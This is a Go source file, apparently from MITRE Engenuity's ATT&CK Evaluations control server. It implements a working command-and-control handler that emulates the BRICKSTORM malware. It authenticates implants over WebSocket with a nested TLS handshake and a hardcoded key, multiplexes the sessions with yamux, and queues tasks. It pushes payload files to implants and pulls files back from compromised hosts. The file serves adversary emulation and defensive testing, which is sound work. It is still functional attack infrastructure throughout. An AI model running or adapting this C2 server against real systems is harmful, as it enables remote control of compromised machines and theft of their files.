package brickstorm

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"

	"attackevals.mitre-engenuity.org/control_server/config"
	"attackevals.mitre-engenuity.org/control_server/handlers/base_handler"
	"attackevals.mitre-engenuity.org/control_server/handlers/handler_manager"
	"attackevals.mitre-engenuity.org/control_server/handlers/handler_util"
	"attackevals.mitre-engenuity.org/control_server/handlers/brickstorm/wsconn"
	"attackevals.mitre-engenuity.org/control_server/sslcerts"
	"attackevals.mitre-engenuity.org/control_server/util"

	"github.com/gorilla/mux"
	"github.com/gorilla/websocket"
	"github.com/hashicorp/yamux"
)

const (
	HANDLER_NAME      = "brickstorm"
	AUTH_KEY          = "brickstorm"
	HEARTBEAT_CADENCE = 30 * time.Second

	MAX_FILE_CHUNK     = 1024 * 1024 //1MB
	FILE_DOWNLOAD_TASK = "put-file"
	FILE_UPLOAD_TASK   = "get-file"

	HEARTBEAT_CODE = 100
	AUTH_CODE      = 200
	ERROR_CODE     = 500
)

var (
	SERVER_ERR_MSG  = []byte("Internal server error\n")
	AUTHKEY_ERR_MSG = []byte("Invalid auth key")

	SERVER_AUTH_ACK = []byte{0xDF, 0xCC, 0xFE}
	CLIENT_AUTH_ACK = []byte{0xFE, 0xCC, 0xCC}

	DEFAULT_PAYLOAD_DIR = filepath.Join(filepath.Dir(util.ProjectRoot), "payloads")

	// Define upgrader for Websocket connection
	upgrader = websocket.Upgrader{}
)

type AuthMessage struct {
	Code int    `json:"code"`
	Ack  []byte `json:"ack"`
}

type ClientMessage struct {
	Code      int      `json:"code,omitempty"`
	Data      string   `json:"data,omitempty"`
	FileInfo  []string `json:"fileinfo,omitempty"`
	FileBytes []byte   `json:"filebytes,omitempty"`
}

type ServerMessage struct {
	Code     int    `json:"code,omitempty"`
	Handler  int    `json:"handler,omitempty"`
	Endpoint string `json:"endpoint,omitempty"`
	Data     []byte `json:"data,omitempty"`
	FilePath string `json:"filepath,omitempty"`
	Append   string `json:"append,omitempty"`
	Offset   int    `json:"offset,omitempty"`
}

type TaskPacket struct {
	Id       int    `json:"id"`
	Endpoint string `json:"endpoint"`
	Args     string `json:"args"`
	FilePath string `json:"filepath"`
	Payload  string `json:"payload"`
	Append   string `json:"append"`
	Offset   int    `json:"offset"`
}

type BrickstormHandler struct {
	baseHandler        *base_handler.BaseHandlerUtil
	wrappedFuncHandles *WrappedFuncHandles

	// to be initialized after init()
	server     *http.Server
	payloadDir string
	certFile   string
	keyFile    string
}

type WrappedFuncHandles struct {
	randBytesGetter handler_util.RandBytesGetter
}

// Factory method for creating the Brickstorm C2 handler
func BrickstormHandlerFactory(funcHandles *WrappedFuncHandles) *BrickstormHandler {
	baseHandler := base_handler.BaseHandlerFactory(HANDLER_NAME)

	return &BrickstormHandler{
		baseHandler:        baseHandler,
		wrappedFuncHandles: funcHandles,
	}
}

// Creates and adds the Brickstorm C2 handler to the map of available C2 handlers.
func init() {
	// use production function wrappers
	wrappedFuncHandles := &WrappedFuncHandles{
		randBytesGetter: handler_util.GetRandomBytes,
	}
	handler_manager.RegisterAvailableHandler(BrickstormHandlerFactory(wrappedFuncHandles))
}

func (i *BrickstormHandler) GetName() string {
	return HANDLER_NAME
}

// StartHandler starts the C2 handler
func (i *BrickstormHandler) StartHandler(restAddress string, configEntry config.HandlerConfigEntry) error {
	// set the bind and REST API addresses for the base handler
	err := i.baseHandler.SetBindAddr(configEntry)
	if err != nil {
		return err
	}
	i.baseHandler.SetRestApiAddr(restAddress)
	i.baseHandler.HandlerLogInfo("Starting %s Handler to listen on %s", i.baseHandler.Name, i.baseHandler.BindAddr)

	// Get the payload directory for file download
	i.payloadDir, err = config.GetHandlerPayloadDir(configEntry)
	if err != nil {
		i.payloadDir = DEFAULT_PAYLOAD_DIR
	}

	// set the https bool to true/false
	https, ok := configEntry["https"]
	var useHTTPS bool
	if !ok {
		useHTTPS = false
	}
	useHTTPS, _ = https.(bool)

	// initialize URL router
	urlRouter := mux.NewRouter()

	// bind HTTP routes to their functions
	urlRouter.HandleFunc("/api", i.HandleSocketConnection)

	i.server = &http.Server{
		Addr:         i.baseHandler.BindAddr,
		WriteTimeout: time.Second * 15,
		ReadTimeout:  time.Second * 15,
		IdleTimeout:  time.Second * 60,
		Handler:      urlRouter,
	}

	certFileVal, ok := configEntry["cert_file"]
	if !ok {
		certFileVal = ""
	}
	i.certFile, _ = certFileVal.(string)
	keyFileVal, ok := configEntry["key_file"]
	if !ok {
		keyFileVal = ""
	}
	i.keyFile, _ = keyFileVal.(string)

	if needToGenCert := sslcerts.CheckCert(i.certFile, i.keyFile); needToGenCert {
		i.certFile, i.keyFile = sslcerts.GenerateSSLcert("brickstorm", i.baseHandler.BindAddr)
	}

	if useHTTPS {
		i.baseHandler.HandlerLogInfo("Configured to use HTTPS / WSS")
		i.baseHandler.HandlerLogInfo("%s HTTPS cert: %s.", HANDLER_NAME, i.certFile)
		i.baseHandler.HandlerLogInfo("%s HTTPS key: %s", HANDLER_NAME, i.keyFile)

		// start handler in goroutine so it doesn't block
		go func() {
			err := i.server.ListenAndServeTLS(i.certFile, i.keyFile)
			if err != nil && err.Error() != "http: Server closed" {
				i.baseHandler.HandlerLogError(err.Error())
			}
		}()

	} else {
		i.baseHandler.HandlerLogInfo("Configured to use HTTP / WS")

		// start handler in goroutine so it doesn't block
		go func() {
			err := i.server.ListenAndServe()
			if err != nil && err.Error() != "http: Server closed" {
				i.baseHandler.HandlerLogError(err.Error())
			}
		}()
	}

	return nil
}

// StopHandler stops the C2 handler
func (i *BrickstormHandler) StopHandler() error {
	i.baseHandler.HandlerLogInfo("Stopping %s Handler", i.baseHandler.Name)
	emptyContext := context.Background()
	return i.server.Shutdown(emptyContext)
}

func (i *BrickstormHandler) HandleSocketConnection(w http.ResponseWriter, r *http.Request) {
	implantId := r.Header.Get("Authorization")
	if implantId == "" {
		i.baseHandler.HandlerLogError("HandleSocketConnection: Authorization header not included in websocket request.")
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(SERVER_ERR_MSG)
		return
	}

	// Upgrade the websocket connection
	upgrader.CheckOrigin = func(r *http.Request) bool { return true }
	wsConn, err := upgrader.Upgrade(w, r, nil)
	if err != nil {
		i.baseHandler.HandlerLogError("Failed to upgrade websocket connection: ", err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write(SERVER_ERR_MSG)
		return
	}
	conn := wsconn.NewWsNetConn(wsConn)

	// Perform nested TLS handshake
	cert, err := tls.LoadX509KeyPair(i.certFile, i.keyFile)
	if err != nil {
		i.baseHandler.HandlerLogError("Failed to load TLS cert, dropping connection")
		if err := wsconn.WriteJSON(conn, ServerMessage{Code: ERROR_CODE, Data: SERVER_ERR_MSG}); err != nil {
			i.baseHandler.HandlerLogError(fmt.Sprintf("Failed to write error message to new request: %s", err.Error()))
		}
		conn.Close()
		return
	}
	cfg := &tls.Config{
		Certificates: []tls.Certificate{cert},
		MinVersion:   tls.VersionTLS12,
	}

	tlsConn := tls.Server(conn, cfg)
	if err := tlsConn.Handshake(); err != nil {
		i.baseHandler.HandlerLogError("Failed to perform nested TLS handshake, dropping connection")
		tlsConn.Close()
		return
	}

	// Perform manual handshake before registering session with RestAPI
	if ok := i.performManualHandshake(tlsConn); !ok {
		i.baseHandler.HandlerLogError("Failed to perform manual handshake with new request, dropping connection")
		if err := wsconn.WriteJSON(tlsConn, ServerMessage{Code: ERROR_CODE, Data: AUTHKEY_ERR_MSG}); err != nil {
			i.baseHandler.HandlerLogError(fmt.Sprintf("Failed to write error message to new request: %s", err.Error()))
		}
		return
	}

	// Register session with the RestAPI
	if !i.baseHandler.HasImplantSession(implantId) {
		i.baseHandler.HandlerLogInfo("Received first-time websocket request from %s. Creating session.", implantId)
		sessionData := map[string]string{"guid": implantId}
		err = i.baseHandler.RegisterNewImplant(implantId, sessionData)
		if err != nil {
			i.baseHandler.HandlerLogError("Failed to register implant session for implant ID %s: %s", implantId, err.Error())
			w.WriteHeader(http.StatusInternalServerError)
			w.Write(SERVER_ERR_MSG)
			tlsConn.Close()
			return
		}
	} else {
		i.baseHandler.HandlerLogInfo("Received reconnect request from %s.", implantId)
	}

	i.baseHandler.HandlerLogInfo("Websocket connection established for %s.", implantId)
	go i.manageWsClient(tlsConn, implantId)
}

func (i *BrickstormHandler) performManualHandshake(tlsConn *tls.Conn) bool {
	// Wait for client to initiate manual handshake
	var m ClientMessage
	if err := wsconn.ReadJSON(tlsConn, &m); err != nil {
		i.baseHandler.HandlerLogError("Failed to read handshake message: %s", err.Error())
		return false
	}
	// Compare auth keys: if matching complete handshake, if not return false to drop connection
	if m.Data != AUTH_KEY {
		i.baseHandler.HandlerLogError("Implant provided invalid auth key, %+v", m)
		return false
	}

	if err := wsconn.WriteJSON(tlsConn, AuthMessage{Code: AUTH_CODE, Ack: SERVER_AUTH_ACK}); err != nil {
		i.baseHandler.HandlerLogError("Failed to write handshake ACK to client: %s", err.Error())
		return false
	}

	// wait for final implant ACK to complete handshake
	var ackResp AuthMessage
	if err := wsconn.ReadJSON(tlsConn, &ackResp); err != nil {
		i.baseHandler.HandlerLogError("Failed to read handshake message: %s", err.Error())
		return false
	}
	if !bytes.Equal(ackResp.Ack, CLIENT_AUTH_ACK) {
		i.baseHandler.HandlerLogError("Implant ACK response does not match expected: %x =/= %x", ackResp.Ack, CLIENT_AUTH_ACK)
		return false
	}
	return true
}

func (i *BrickstormHandler) manageWsClient(c *tls.Conn, implantId string) {
	// multiplex the connection
	session, err := yamux.Client(c, nil)
	if err != nil {
		i.baseHandler.HandlerLogError("Yamux client session failed, closing connection: %s", err.Error())
		c.Close()
		return
	}
	defer func() {
		i.baseHandler.HandlerLogError("Closing connection with %s.", implantId)
		session.Close()
	}()

	for {
		//check if session is still open
		if session.IsClosed() {
			i.baseHandler.HandlerLogError("Multiplex session with %s closed.", implantId)
			return
		}

		// check if task is available
		taskStr, err := i.baseHandler.GetImplantTask(implantId)
		if err != nil {
			i.baseHandler.HandlerLogError("Failed to get task for session ID %s: %s", implantId, err.Error())
			continue
		}

		stream, err := session.Open()
		if err != nil {
			i.baseHandler.HandlerLogError("Open tasking stream failed for %s: %s", implantId, err.Error())
			continue
		}

		if taskStr != "" {
			go i.handleTask(stream, taskStr, implantId)
		} else {
			go i.handleHeartbeat(stream, implantId)
		}
		time.Sleep(HEARTBEAT_CADENCE)
	}
}

func (i *BrickstormHandler) handleHeartbeat(stream net.Conn, implantId string) {
	defer stream.Close()

	if err := json.NewEncoder(stream).Encode(ServerMessage{Handler: HEARTBEAT_CODE}); err != nil {
		i.baseHandler.HandlerLogError("Failed to write heartbeat to client %s: ", implantId, err.Error())
		return
	}

	// Wait for client response
	var resp ClientMessage
	if err := json.NewDecoder(stream).Decode(&resp); err != nil {
		i.baseHandler.HandlerLogError("Failed to read message from %s: %s", implantId, err.Error())
		return
	}
	i.baseHandler.HandlerLogDebug("Received heartbeat from %s", implantId)
}

func (i *BrickstormHandler) handleTask(stream net.Conn, taskStr string, implantId string) {
	defer stream.Close()
	i.baseHandler.HandlerLogInfo("Tasking implant %s with task: %s", implantId, taskStr)

	// extract task string
	taskPacket, payloadName, err := i.ConvertTaskToResponse(taskStr)
	if err != nil {
		i.baseHandler.HandlerLogError("Failed to convert task string to struct for %s: %s", implantId, err.Error())
		return
	}

	// want to handle a file download/upload tasks in separate functions
	var resp ClientMessage
	switch taskPacket.Endpoint {
	case FILE_DOWNLOAD_TASK:
		resp, err = i.handleFileDownloadTask(stream, &taskPacket, payloadName, implantId)
		if err != nil {
			i.baseHandler.HandlerLogError("Failed to send download task to %s: %s", implantId, err.Error())
			return
		}
	case FILE_UPLOAD_TASK:
		resp, err = i.handleFileUploadTask(stream, &taskPacket, implantId)
		if err != nil {
			i.baseHandler.HandlerLogError("Failed to send download task to %s: %s", implantId, err.Error())
			return
		}
	default:
		if err := json.NewEncoder(stream).Encode(taskPacket); err != nil {
			i.baseHandler.HandlerLogError("Failed to write message to %s: %s", implantId, err.Error())
			return
		}

		// Wait for implant response
		if err := json.NewDecoder(stream).Decode(&resp); err != nil {
			i.baseHandler.HandlerLogError("Failed to read message from %s: %s", implantId, err.Error())
			return
		}
	}

	// Register task output
	i.baseHandler.HandlerLogInfo("Received task response from %s. Registering task output.", implantId)
	var respBytes []byte
	if len(resp.FileInfo) > 0 {
		fileInfoStr := strings.Join(resp.FileInfo, "\n")
		respBytes = []byte(fileInfoStr)
	} else {
		respBytes = []byte(resp.Data)
	}
	if resp.Code == ERROR_CODE {
		respBytes, _ = json.Marshal(resp)
	}
	if _, err := i.baseHandler.RegisterTaskOutput(implantId, respBytes); err != nil {
		i.baseHandler.HandlerLogError("Failed to register response for implant ID %s: %s", implantId, err.Error())
		return
	}
}

func (i *BrickstormHandler) handleFileDownloadTask(stream net.Conn, taskPacket *ServerMessage, payloadName string, implantId string) (ClientMessage, error) {
	// Open file handle
	handle, err := os.Open(filepath.Join(i.payloadDir, payloadName))
	if err != nil {
		return ClientMessage{}, err
	}
	defer handle.Close()

	// get total file size
	fileInfo, _ := handle.Stat()
	i.baseHandler.HandlerLogDebug("Sending file %s to %s, total file bytes: %d", payloadName, implantId, fileInfo.Size())

	decoder := json.NewDecoder(stream)
	encoder := json.NewEncoder(stream)

	offset := 0
	buffer := make([]byte, MAX_FILE_CHUNK)
	for {
		// want to read the file in MAX_CHUNK_SIZE chunks
		bytesRead, readErr := handle.ReadAt(buffer, int64(offset))
		if bytesRead > 0 {
			task := *taskPacket
			task.Data = buffer[:bytesRead]
			if err := encoder.Encode(task); err != nil {
				return ClientMessage{}, err
			}
			offset += bytesRead
			taskPacket.Append = "yes"

			// after we send the bytes, we wait for the response - if we have reached the end of the file we can return and log the task output, otherwise we continue the loop
			var resp ClientMessage
			if err := decoder.Decode(&resp); err != nil {
				return resp, err
			}
			if readErr == io.EOF || int64(offset) == fileInfo.Size() {
				return resp, nil
			}
		}

		if readErr == io.EOF {
			break
		}
		if readErr != nil {
			return ClientMessage{}, readErr
		}
	}
	return ClientMessage{}, nil
}

func (i *BrickstormHandler) handleFileUploadTask(stream net.Conn, taskPacket *ServerMessage, implantId string) (ClientMessage, error) {
	filename := filepath.Base(taskPacket.FilePath)
	file, err := os.OpenFile(filepath.Join(util.UploadDir, filename), os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return ClientMessage{}, errors.New(fmt.Sprintf("failed to open dest file for upload: %s", err.Error()))
	}
	defer file.Close()
	i.baseHandler.HandlerLogInfo("Received file upload request to upload file as %s.", filename)

	decoder := json.NewDecoder(stream)
	encoder := json.NewEncoder(stream)

	offset := taskPacket.Offset
	for {
		task := *taskPacket
		if err := encoder.Encode(task); err != nil {
			i.baseHandler.HandlerLogError("Failed to write message to %s: %s", implantId, err.Error())
			return ClientMessage{}, err
		}

		// Wait for implant response
		var resp ClientMessage
		if err := decoder.Decode(&resp); err != nil {
			return resp, err
		}

		// if error code or no file bytes sent we can return, otherwise write the file bytes, set the offset, and keep looping
		if resp.Code == ERROR_CODE || len(resp.FileBytes) == 0 {
			return resp, nil
		}
		if _, err = file.Write(resp.FileBytes); err != nil {
			return resp, errors.New(fmt.Sprintf("failed to write to dest file for upload: %s", err.Error()))
		}
		offset += len(resp.FileBytes)
		taskPacket.Offset = offset
	}
}

func (i *BrickstormHandler) ConvertTaskToResponse(taskStr string) (ServerMessage, string, error) {
	trimmedTask := strings.TrimSpace(taskStr)
	var taskPacket TaskPacket
	if err := json.Unmarshal([]byte(trimmedTask), &taskPacket); err != nil {
		return ServerMessage{}, "", err
	}

	if taskPacket.Id == 0 {
		return ServerMessage{}, "", errors.New("missing command ID")
	}

	if taskPacket.Endpoint != "" && taskPacket.Endpoint != FILE_DOWNLOAD_TASK && taskPacket.Endpoint != FILE_UPLOAD_TASK {
		if taskPacket.FilePath == "" {
			return ServerMessage{}, "", errors.New("must include file path")
		}
		argsStr, _ := json.Marshal(map[string]string{"name": taskPacket.FilePath})
		taskPacket.Args = string(argsStr)
	}

	// extract task parts into server message
	return ServerMessage{
		Handler:  taskPacket.Id,
		Endpoint: taskPacket.Endpoint,
		Data:     []byte(taskPacket.Args),
		FilePath: taskPacket.FilePath,
		Append:   taskPacket.Append,
		Offset:   taskPacket.Offset,
	}, taskPacket.Payload, nil
}
